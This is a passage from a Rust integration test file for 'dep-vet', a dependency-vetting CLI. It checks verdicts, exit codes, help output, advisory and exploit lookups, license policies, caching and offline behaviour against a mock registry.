    assert_eq!(value["exit_code"], 1);
    assert_eq!(value["weekly_downloads"], 42);
    assert_eq!(value["findings"][0]["id"], "install-scripts");
}

#[test]
fn exact_version_is_requested_and_used() {
    let package = PackageFixture::clean("versioned-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "versioned-pkg@1.0.0"])
        .assert()
        .success()
        .stdout(predicate::str::contains("versioned-pkg@1.0.0"));

    let requests = registry.requests();
    assert_eq!(requests.first().map(String::as_str), Some("/versioned-pkg"));
}

#[test]
fn scoped_names_are_encoded_as_one_path_segment() {
    let package = PackageFixture::clean("@scope/pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "@scope/pkg"])
        .assert()
        .success()
        .stdout(predicate::str::contains("@scope/pkg@1.0.0"));

    let requests = registry.requests();
    assert_eq!(requests.first().map(String::as_str), Some("/@scope%2Fpkg"));
}

#[test]
fn unknown_package_is_a_tool_error_not_a_verdict() {
    let registry = registry_with(&[], None);

    registry
        .command()
        .args(["npm", "ghost-pkg"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("was not found on npm"))
        .stderr(predicate::str::contains("this is not a verdict"));
}

#[test]
fn unknown_version_is_a_tool_error_with_guidance() {
    let package = PackageFixture::clean("versioned-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "versioned-pkg@9.9.9"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "exact version or dist-tag, not a range",
        ));
}

#[test]
fn malformed_registry_response_is_reported_clearly() {
    let mut routes = HashMap::new();
    routes.insert(
        "/broken-pkg".to_string(),
        (200, "{ this is not json".to_string()),
    );
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["npm", "broken-pkg"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("could not read"));
}

#[test]
fn registry_failure_with_500_is_a_tool_error() {
    let mut routes = HashMap::new();
    routes.insert("/flaky-pkg".to_string(), (500, "{}".to_string()));
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["npm", "flaky-pkg"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("HTTP 500"));
}

#[test]
fn download_count_failure_does_not_fail_the_check() {
    let package = PackageFixture::clean("no-stats-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "no-stats-pkg", "--json"])
        .assert()
        .success();

    let output = registry
        .command()
        .args(["npm", "no-stats-pkg", "--json"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["weekly_downloads"], serde_json::Value::Null);
}

#[test]
fn invalid_spec_never_reaches_the_network() {
    let registry = registry_with(&[], None);

    registry
        .command()
        .args(["npm", "foo bar"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "characters the registry does not allow",
        ));

    assert!(registry.requests().is_empty());
}

#[test]
fn no_color_wins_over_force_color() {
    let package = PackageFixture::clean("plain-pkg");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .env("FORCE_COLOR", "1")
        .args(["--no-color", "npm", "plain-pkg"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();

    let text = String::from_utf8_lossy(&output);
    assert!(!text.contains('\u{1b}'), "output contained ANSI escapes");
}

#[test]
fn force_color_produces_ansi() {
    let package = PackageFixture::clean("painted-pkg");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .env("FORCE_COLOR", "1")
        .env_remove("NO_COLOR")
        .args(["npm", "painted-pkg"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();

    let text = String::from_utf8_lossy(&output);
    assert!(text.contains('\u{1b}'), "expected ANSI escapes");
}

#[test]
fn force_color_zero_and_false_disable_ansi() {
    let package = PackageFixture::clean("unpainted-pkg");
    let registry = registry_with(&[package], None);
    for value in ["0", "false"] {
        let output = registry
            .command()
            .env("FORCE_COLOR", value)
            .env_remove("NO_COLOR")
            .args(["npm", "unpainted-pkg"])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let text = String::from_utf8_lossy(&output);
        assert!(!text.contains('\u{1b}'), "FORCE_COLOR={value}: {text}");
    }
}

#[test]
fn ascii_flag_and_env_fold_human_symbols() {
    let package = PackageFixture::clean("ascii-pkg");
    let registry = registry_with(&[package], None);

    let plain = registry
        .command()
        .args(["npm", "ascii-pkg"])
        .assert()
        .success()
        .get_output()
        .stdout
        .clone();
    let plain = String::from_utf8_lossy(&plain);
    assert!(plain.contains('·'), "{plain}");

    for mut command in [
        {
            let mut command = registry.command();
            command.args(["npm", "ascii-pkg", "--ascii"]);
            command
        },
        {
            let mut command = registry.command();
            command.env("DEPVET_ASCII", "1");
            command.args(["npm", "ascii-pkg"]);
            command
        },
    ] {
        let output = command.assert().success().get_output().stdout.clone();
        let text = String::from_utf8_lossy(&output);
        assert!(!text.contains('·'), "{text}");
        assert!(!text.contains('—'), "{text}");
        assert!(text.contains(" - npm"), "{text}");
    }
}

fn binary() -> Command {
    dep_vet()
}

/// The command list is long enough that a flat alphabetical dump hides the
/// surface; group it, and show globals once under their own heading.
/// A single-package report and a lockfile audit use one envelope shape, with a
/// `kind` field to tell them apart.
#[test]
fn single_package_json_uses_the_audit_envelope() {
    let package = PackageFixture::clean("envelope-pkg");
    let registry = registry_with(&[package], None);
    let value: serde_json::Value = serde_json::from_slice(
        &registry
            .command()
            .args(["npm", "envelope-pkg", "--json"])
            .assert()
            .code(0)
            .get_output()
            .stdout,
    )
    .unwrap();
    assert_eq!(value["kind"], "package");
    assert_eq!(value["packages"][0]["name"], "envelope-pkg");
    assert_eq!(value["packages"][0]["ecosystem"], "npm");
}

/// Every human renderer ends with the same verdict shape, so a reader (and a
/// log scraper) does not have to learn two formats.
#[test]
fn every_command_prints_the_same_verdict_line() {
    let suspicious = PackageFixture {
        version: "0.0.2-security",
        ..PackageFixture::clean("crossenv")
    };
    let registry = registry_with(&[suspicious], None);
    let single = registry
        .command()
        .args(["npm", "crossenv"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let single = String::from_utf8_lossy(&single);
    assert!(
        single
            .lines()
            .any(|line| line.starts_with("HIGH (exit 2) · ")),
        "{single}"
    );

    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("crossenv", "0.0.2-security")]),
    );
    let audit = registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let audit = String::from_utf8_lossy(&audit);
    assert!(
        audit
            .lines()
            .any(|line| line.trim_start().starts_with("HIGH (exit 2) · ")),
        "{audit}"
    );
}

#[test]
fn help_groups_ecosystems_and_automation() {
    let help = dep_vet()
        .args(["--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8_lossy(&help);
    for heading in ["Ecosystems:", "Lockfiles:", "Automation:", "Maintenance:"] {
        assert!(text.contains(heading), "missing {heading}:\n{text}");
    }
    for command in ["npm", "lock", "guard", "cache"] {
        let line = format!("\n  {command} ");
        assert_eq!(
            text.matches(&line).count(),
            1,
            "{command} must appear once:\n{text}"
        );
    }

    let npm = dep_vet()
        .args(["npm", "--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let npm = String::from_utf8_lossy(&npm);
    assert!(npm.contains("Global options:"), "{npm}");
    for flag in ["--no-cache", "--config", "--no-local", "--fail-on"] {
        assert_eq!(
            npm.matches(flag).count(),
            1,
            "{flag} must be printed once:\n{npm}"
        );
    }

    let audit = dep_vet()
        .args(["audit", "--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let audit = String::from_utf8_lossy(&audit);
    for flag in ["--no-cache", "--config", "--jobs", "--fail-on"] {
        assert_eq!(
            audit.matches(flag).count(),
            1,
            "{flag} must be printed once:\n{audit}"
        );
    }
}

#[test]
fn help_subcommand_matches_grouped_help() {
    let grouped = binary()
        .arg("--help")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let help = binary()
        .arg("help")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    assert_eq!(help, grouped, "`dep-vet help` should be the grouped index");

    let grouped = String::from_utf8(grouped).unwrap();
    assert!(grouped.contains("config file"), "{grouped}");
    assert!(!grouped.contains("allowlist"), "{grouped}");
}

#[test]
fn top_level_help_shows_value_names_possible_values_and_version() {
    let output = binary()
        .args(["--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    for expected in [
        "-V, --version",
        "--config <PATH>",
        "--jobs <N>",
        "--fail-on <FAIL_ON>",
        "--offline",
        "possible values: info, warn, high",
    ] {
        assert!(text.contains(expected), "missing {expected:?}:\n{text}");
    }
}

#[test]
fn subcommand_help_hides_flags_the_command_rejects() {
    let output = binary()
        .args(["fix", "--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let fix = String::from_utf8(output).unwrap();
    assert!(!fix.contains("--fail-on"), "{fix}");
    assert!(!fix.contains("--no-local"), "{fix}");

    let output = binary()
        .args(["tree", "--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let tree = String::from_utf8(output).unwrap();
    assert!(!tree.contains("--fail-on"), "{tree}");
    assert!(!tree.contains("--jobs"), "{tree}");

    let output = binary()
        .args(["hook", "install", "--help"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let hook = String::from_utf8(output).unwrap();
    for target in ["claude", "codex", "cursor", "git", "opencode"] {
        assert!(
            hook.contains(target),
            "{target} missing from hook help:\n{hook}"
        );
    }
}

#[test]
fn inspect_input_errors_say_what_to_pass() {
    binary()
        .args(["inspect", "npm", "lodash"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains(
            "inspect needs an exact version, e.g. dep-vet inspect npm lodash@<version>",
        ));

    binary()
        .args(["inspect", "cargo", "serde@1.0.0"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("crates"))
        .stderr(predicate::str::contains("unknown ecosystem"));

    dep_vet()
        .args(["npm", "express@"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("version or tag is empty"));
}

#[test]
fn default_lockfile_discovery_finds_non_npm_lockfiles() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join("Cargo.lock"),
        r#"version = 3

[[package]]
name = "serde"
version = "1.0.229"
source = "registry+https://github.com/rust-lang/crates.io-index"
"#,
    )
    .unwrap();
    let output = dep_vet()
        .current_dir(directory.path())
        .args(["sbom", "--format", "cyclonedx"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let components = value["components"].as_array().unwrap();
    assert!(
        components
            .iter()
            .any(|component| component["purl"] == "pkg:cargo/serde@1.0.229"),
        "{value}"
    );
}

#[test]
fn unknown_subcommand_is_a_tool_error_not_a_verdict() {
    binary()
        .args(["sbt", "com.example:thing"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("usage error"))
        .stderr(predicate::str::contains("not a verdict"));
}

#[test]
fn missing_subcommand_is_a_tool_error() {
    binary()
        .assert()
        .code(3)
        .stderr(predicate::str::contains("usage error"));
}

#[test]
fn unknown_flag_is_a_tool_error() {
    binary()
        .args(["npm", "express", "--pretty"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("unexpected argument"));
}

#[test]
fn help_exits_zero() {
    binary()
        .arg("--help")
        .assert()
        .code(0)
        .stdout(predicate::str::contains("Usage: dep-vet"));
}

#[test]
fn version_exits_zero() {
    binary()
        .arg("--version")
        .assert()
        .code(0)
        .stdout(predicate::str::contains(env!("CARGO_PKG_VERSION")));
}

#[test]
fn help_leads_with_usage_and_keeps_the_wordmark_out() {
    let output = binary()
        .arg("--help")
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let text = String::from_utf8(output).unwrap();
    assert!(!text.contains("THE DEPENDENCY TRUST PROTOCOL"), "{text}");
    let usage_line = text
        .lines()
        .position(|line| line.starts_with("Usage:"))
        .expect("usage line");
    assert!(
        usage_line < 5,
        "usage should lead, found at line {usage_line}"
    );
    assert!(text.contains("Examples:"), "{text}");
}

#[test]
fn man_prints_roff_when_piped_and_honours_roff() {
    for args in [vec!["man"], vec!["man", "--roff"]] {
        let output = dep_vet()
            .args(&args)
            .assert()
            .code(0)
            .get_output()
            .stdout
            .clone();
        let text = String::from_utf8_lossy(&output);
        assert!(text.contains(".TH dep-vet"), "{args:?}: {text}");
    }
}

#[test]
fn piped_output_has_no_wordmark() {
    let package = PackageFixture::clean("clean-pkg");
    let registry = registry_with(&[package], None);

    registry
        .command()
        .args(["npm", "clean-pkg"])
        .assert()
        .success()
        .stdout(predicate::str::contains("THE DEPENDENCY TRUST PROTOCOL").not())
        .stdout(predicate::str::contains("INFO"));
}

const HIGH_ADVISORY: &str = r#"{"results":[{"vulns":[{"id":"GHSA-test-0001"}]}]}"#;

const HIGH_ADVISORY_DETAIL: &str = r#"{
    "id": "GHSA-test-0001",
    "summary": "test advisory for dep-vet",
    "aliases": ["CVE-2026-0001"],
    "database_specific": { "severity": "HIGH" },
    "affected": [
        {
            "package": { "ecosystem": "npm", "name": "advised-pkg" },
            "ranges": [
                {
                    "type": "ECOSYSTEM",
                    "events": [ { "introduced": "0" }, { "fixed": "2.0.0" } ]
                }
            ]
        }
    ]
}"#;

#[test]
fn a_high_advisory_sets_the_verdict() {
    let package = PackageFixture::clean("advised-pkg");
    let registry = registry_and_osv(
        &[package],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );

    registry
        .command()
        .args(["npm", "advised-pkg"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("HIGH (exit 2)"))
        .stdout(predicate::str::contains(
            "GHSA-test-0001 affects this version",
        ))
        .stdout(predicate::str::contains("CVE-2026-0001"))
        .stdout(predicate::str::contains(
            "https://osv.dev/vulnerability/GHSA-test-0001",
        ));
}

#[test]
fn a_kev_listing_is_reported_as_exploited() {
    let package = PackageFixture::clean("advised-pkg");
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, HIGH_ADVISORY.to_string()),
    );
    routes.insert(
        "/v1/vulns/GHSA-test-0001".to_string(),
        (200, HIGH_ADVISORY_DETAIL.to_string()),
    );
    routes.insert(
        "/data/v1/epss?cve=CVE-2026-0001".to_string(),
        (
            200,
            r#"{"data":[{"cve":"CVE-2026-0001","epss":"0.97","percentile":"0.99"}]}"#.to_string(),
        ),
    );
    routes.insert(
        "/kev.json".to_string(),
        (
            200,
            r#"{"vulnerabilities":[{"cveID":"CVE-2026-0001","dateAdded":"2026-03-01","knownRansomwareCampaignUse":"Known","vendorProject":"Acme","product":"Widget"}]}"#
                .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["npm", "advised-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();

    assert_eq!(value["advisories"][0]["epss"]["epss"], 0.97);
    assert_eq!(value["advisories"][0]["kev"]["ransomware"], true);
    let exploited = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["id"] == "known-exploited")
        .expect("the KEV listing must become a finding");
    assert_eq!(exploited["severity"], "warn");
    assert_eq!(exploited["confidence"], "high");
}

#[test]
fn a_failed_exploit_lookup_is_disclosed_without_hiding_the_advisory() {
    let package = PackageFixture::clean("advised-pkg");
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, HIGH_ADVISORY.to_string()),
    );
    routes.insert(
        "/v1/vulns/GHSA-test-0001".to_string(),
        (200, HIGH_ADVISORY_DETAIL.to_string()),
    );
    routes.insert("/kev.json".to_string(), (400, "no".to_string()));
    let registry = MockRegistry::start(routes);

    registry
        .command()
        .args(["npm", "advised-pkg"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains(
            "GHSA-test-0001 affects this version",
        ))
        .stdout(predicate::str::contains(
            "exploit data (source unavailable)",
        ))
        .stdout(predicate::str::contains("is exploited in the wild").not());
}

/// A transport failure must name the cause, not the kernel's errno.
#[test]
fn a_refused_connection_reads_as_a_cause() {
    // Port 1 is privileged and never bound in CI; an ephemeral port can be
    // reused by a concurrently starting mock registry between bind and drop.
    let output = dep_vet()
        .env_remove("DEPVET_CA_BUNDLE")
        .env_remove("SSL_CERT_FILE")
        .env("DEPVET_ALLOW_INSECURE_BASES", "1")
        .env("DEPVET_REGISTRY_BASE", "http://127.0.0.1:1")
        .args(["npm", "refused-pkg"])
        .assert()
        .code(3)
        .get_output()
        .clone();
    let stderr = String::from_utf8_lossy(&output.stderr);
    assert!(stderr.contains("connection refused"), "{stderr}");
    assert!(!stderr.contains("os error"), "{stderr}");
}

#[test]
fn a_denied_license_is_high_risk() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[policy]\ndenied_licenses = [\"MIT\"]\n",
    )
    .unwrap();
    let package = PackageFixture::clean("licensed-pkg");
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "licensed-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["license"], "MIT");
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["id"] == "policy-license-denied")
        .expect("a denied license must be a finding");
    assert_eq!(finding["severity"], "high");
    assert_eq!(finding["confidence"], "high");

    registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "licensed-pkg"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("license denied by policy"));
}

#[test]
fn an_unknown_license_is_not_checked_when_policy_needs_it() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[policy]\nallowed_licenses = [\"MIT\"]\n",
    )
    .unwrap();
    let package = PackageFixture {
        license: None,
        ..PackageFixture::clean("unlicensed-pkg")
    };
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "unlicensed-pkg", "--json"])
        .assert()
        .code(0)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert!(
        value["not_checked"]
            .as_array()
            .unwrap()
            .iter()
            .any(|item| item == "license")
    );
    assert!(
        !value["findings"]
            .as_array()
            .unwrap()
            .iter()
            .any(|finding| finding["id"]
                .as_str()
                .is_some_and(|id| id.starts_with("policy-")))
    );
}

#[test]
fn policy_download_floor_warns_below_the_minimum() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[policy]\nmin_weekly_downloads = 100\n",
    )
    .unwrap();
    let package = PackageFixture::clean("quiet-pkg");
    let registry = registry_with(&[package], Some(99));

    registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "quiet-pkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("downloads below the policy floor"))
        .stdout(predicate::str::contains("99 weekly downloads"));
}

#[test]
fn policy_release_age_high_severity_exits_2() {
    let directory = tempfile::tempdir().unwrap();
    std::fs::write(
        directory.path().join(".depvet.toml"),
        "[policy]\nmin_release_age_days = 7\nseverity = \"high\"\n",
    )
    .unwrap();
    let package = PackageFixture {
        published_days_ago: 1,
        ..PackageFixture::clean("fresh-pkg")
    };
    let registry = registry_with(&[package], None);

    let output = registry
        .command()
        .current_dir(directory.path())
        .args(["npm", "fresh-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["id"] == "policy-min-release-age")
        .expect("a fresh release must violate the policy");
    assert_eq!(finding["severity"], "high");
}

#[test]
fn a_scorecard_is_rendered_and_low_scores_pair_with_publisher_changes() {
    let mut package = PackageFixture::clean("scored-pkg");
    package.publisher = "mallory";
    let mut routes = HashMap::new();
    routes.insert(package.route(), (200, package.to_json()));
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    routes.insert(
        "/v3alpha/projects/github.com%2Falice%2Frepo".to_string(),
        (
            200,
            r#"{"scorecard":{"date":"2026-08-24T00:00:00Z","overallScore":3.2,"checks":[
                {"name":"Maintained","score":2},
                {"name":"Code-Review","score":4},
                {"name":"Signed-Releases","score":-1}
            ]}}"#
                .to_string(),
        ),
    );
    let registry = MockRegistry::start(routes);

    let output = registry
        .command()
        .args(["npm", "scored-pkg", "--json"])
        .assert()
        .code(1)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["scorecard"]["overall"], 3.2);
    assert_eq!(value["scorecard"]["checks"][0]["name"], "Maintained");
    assert!(
        value["not_checked"]
            .as_array()
            .is_none_or(|items| !items.iter().any(|item| item == "scorecard"))
    );
    let finding = value["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|finding| finding["id"] == "low-scorecard")
        .expect("a low score plus a publisher change is a finding");
    assert_eq!(finding["severity"], "info");

    registry
        .command()
        .args(["npm", "scored-pkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("3.2/10 (OpenSSF, 2026-08-24)"))
        .stdout(predicate::str::contains(
            "Maintained 2, Code-Review 4, Signed-Releases n/a",
        ));
}

#[test]
fn a_high_advisory_report_suggests_the_fixed_version() {
    let package = PackageFixture::clean("advised-pkg");
    let registry = registry_and_osv(
        &[package],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );

    registry
        .command()
        .args(["npm", "advised-pkg"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("fixed in 2.0.0"))
        .stdout(predicate::str::contains("GHSA-test-0001"))
        .stdout(predicate::str::contains("major jump, may break"));

    let output = registry
        .command()
        .args(["npm", "advised-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["upgrades"][0]["fixed"][0], "2.0.0");
}

#[test]
fn audit_block_suggests_fixes_and_keeps_the_exit_code() {
    let repo = Repo::new();
    repo.write(
        "package-lock.json",
        &lockfile_json(&[("advised-pkg", "1.0.0")]),
    );

    let registry = registry_and_osv(
        &[PackageFixture::clean("advised-pkg")],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );

    registry
        .command()
        .current_dir(repo.path())
        .args(["audit", "package-lock.json"])
        .assert()
        .code(2)
        .stdout(predicate::str::contains("what to do"))
        .stdout(predicate::str::contains("advised-pkg 1.0.0"))
        .stdout(predicate::str::contains("→ 2.0.0"))
        .stdout(predicate::str::contains("HIGH (exit 2)"));
}

#[test]
fn advisory_failure_is_reported_and_fails_the_default_gate() {
    let package = PackageFixture::clean("offline-osv-pkg");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);

    registry
        .command()
        .args(["npm", "offline-osv-pkg"])
        .assert()
        .code(1)
        .stdout(predicate::str::contains("no findings"))
        .stdout(predicate::str::contains("advisories (source unavailable)"));
}

#[test]
fn json_includes_advisories() {
    let package = PackageFixture::clean("advised-pkg");
    let registry = registry_and_osv(
        &[package],
        None,
        200,
        HIGH_ADVISORY,
        Some(("GHSA-test-0001", HIGH_ADVISORY_DETAIL)),
    );

    let output = registry
        .command()
        .args(["npm", "advised-pkg", "--json"])
        .assert()
        .code(2)
        .get_output()
        .stdout
        .clone();
    let value: serde_json::Value = serde_json::from_slice(&output).unwrap();
    assert_eq!(value["advisories"][0]["id"], "GHSA-test-0001");
    assert_eq!(value["advisories"][0]["severity"], "high");
    assert_eq!(value["findings"][0]["id"], "advisory");
}

#[test]
fn repeated_runs_are_served_from_the_cache() {
    let package = PackageFixture::clean("cached-pkg");
    let registry = registry_with(&[package], Some(10));
    let cache_dir = tempfile::tempdir().unwrap();

    let run = || {
        registry
            .command()
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .args(["npm", "cached-pkg"])
            .assert()
            .success();
    };

    run();
    let after_first = registry.requests().len();
    assert!(
        after_first >= 3,
        "expected registry, downloads, and OSV calls"
    );

    run();
    assert_eq!(
        registry.requests().len(),
        after_first,
        "second run should hit the cache"
    );
}

#[test]
fn offline_cold_cache_is_a_tool_error_and_never_contacts_the_registry() {
    let package = PackageFixture::clean("offline-cold-pkg");
    let registry = registry_with(&[package], None);
    let cache_dir = tempfile::tempdir().unwrap();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-cold-pkg", "--offline"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("offline"));

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_OFFLINE", "1")
        .args(["npm", "offline-cold-pkg"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("offline"));

    assert!(
        registry.requests().is_empty(),
        "offline mode must never send a request"
    );

    registry
        .command()
        .args(["npm", "offline-cold-pkg", "--offline", "--no-cache"])
        .assert()
        .code(3)
        .stderr(predicate::str::contains("cannot be used with"));
}

#[test]
fn offline_serves_a_warmed_or_stale_cache_without_the_network() {
    let package = PackageFixture::clean("offline-warm-pkg");
    let registry = registry_with(&[package], None);
    let cache_dir = tempfile::tempdir().unwrap();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-warm-pkg"])
        .assert()
        .code(0);
    assert!(!registry.requests().is_empty(), "warm run should fetch");
    registry.requests.lock().unwrap().clear();

    // A zero metadata TTL makes the cached packument stale; offline still
    // serves it from the cache instead of touching the network.
    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_CACHE_TTL_SECONDS", "0")
        .args(["npm", "offline-warm-pkg", "--offline"])
        .assert()
        .code(0)
        .stdout(predicate::str::contains("offline-warm-pkg@1.0.0"));
    assert!(
        registry.requests().is_empty(),
        "offline mode must not refresh a stale entry"
    );

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .env("DEPVET_OFFLINE", "1")
        .args(["npm", "offline-warm-pkg"])
        .assert()
        .code(0);
    assert!(
        registry.requests().is_empty(),
        "DEPVET_OFFLINE must not send a request either"
    );
}

#[test]
fn offline_missing_advisory_cache_is_incomplete_exit_three() {
    let package = PackageFixture::clean("offline-no-osv");
    let registry = registry_and_osv(&[package], None, 500, "{}", None);
    let cache_dir = tempfile::tempdir().unwrap();

    registry
        .command()
        .env_remove("DEPVET_NO_CACHE")
        .env("DEPVET_CACHE_DIR", cache_dir.path())
        .args(["npm", "offline-no-osv"])
        .assert()
        .code(1);
    registry.requests.lock().unwrap().clear();

    for extra in [Vec::new(), vec!["--fail-on", "high"]] {
        let mut command = registry.command();
        command
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .args(["npm", "offline-no-osv", "--offline"])
            .args(&extra);
        command
            .assert()
            .code(3)
            .stdout(predicate::str::contains("INCOMPLETE"))
            .stdout(predicate::str::contains("advisories (source unavailable)"));
    }
    assert!(
        registry.requests().is_empty(),
        "offline advisory fallback must not touch the network"
    );
}

#[test]
fn offline_missing_dependency_confusion_probe_is_incomplete_exit_three() {
    let private = registry_with(&[PackageFixture::clean("@acme/offline")], None);
    let mut routes = HashMap::new();
    routes.insert(
        "/v1/querybatch".to_string(),
        (200, NO_ADVISORIES.to_string()),
    );
    let public = MockRegistry::start(routes);
    let home = tempfile::tempdir().unwrap();
    let config_dir = home.path().join(".config").join("dep-vet");
    std::fs::create_dir_all(&config_dir).unwrap();
    std::fs::write(
        config_dir.join("registries.toml"),
        format!(
            "[[registries]]\necosystem = \"npm\"\nmatch = \"@acme\"\nurl = \"{}\"\n",
            private.base
        ),
    )
    .unwrap();
    let cache_dir = tempfile::tempdir().unwrap();
    let work = tempfile::tempdir().unwrap();
    let configure = |command: &mut Command| {
        command
            .env_remove("DEPVET_NO_CACHE")
            .env("DEPVET_CACHE_DIR", cache_dir.path())
            .env("HOME", home.path())
            .env("DEPVET_REGISTRY_BASE", &public.base)
            .env("DEPVET_PUBLIC_REGISTRY_BASE", &public.base)
            .env(
                "DEPVET_DOWNLOADS_BASE",
                format!("{}/downloads", public.base),
            );
    };

    let mut warm = private.command();
    configure(&mut warm);
    warm.current_dir(work.path())
        .args(["npm", "@acme/offline"])
        .assert()
        .code(0);
    private.requests.lock().unwrap().clear();
    public.requests.lock().unwrap().clear();

    let mut offline = private.command();
    configure(&mut offline);
    offline
        .current_dir(work.path())
        .args(["npm", "@acme/offline", "--offline"])
        .assert()
        .code(3)
        .stdout(predicate::str::contains("INCOMPLETE"))
        .stdout(predicate::str::contains("public registry was not checked"));
    assert!(private.requests().is_empty(), "{:?}", private.requests());
    assert!(public.requests().is_empty(), "{:?}", public.requests());

    // Accepting the unchecked-probe finding must not make the offline check
    // look complete.
    std::fs::write(
        work.path().join(".depvet.toml"),
        "[[allow]]\npackage = \"@acme/offline\"\nfinding = \"dependency-confusion-unchecked\"\nreason = \"reviewed\"\n",
    )
    .unwrap();
